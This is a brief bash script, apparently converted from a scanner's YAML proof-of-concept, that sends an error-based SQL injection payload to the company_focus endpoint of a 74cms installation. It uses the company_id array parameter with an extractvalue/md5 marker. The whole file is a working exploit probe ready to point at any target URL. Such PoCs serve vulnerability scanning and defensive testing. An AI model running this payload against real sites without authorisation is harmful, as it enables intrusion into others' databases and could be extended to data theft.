#!/bin/bash
# Converted from pocs\74cms-sqli.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/index.php?m=&c=AjaxPersonal&a=company_focus&company_id[0]=match&company_id[1][0]=aaaaaaa") and extractvalue(1,concat(0x7e,md5(99999999))) -- a"
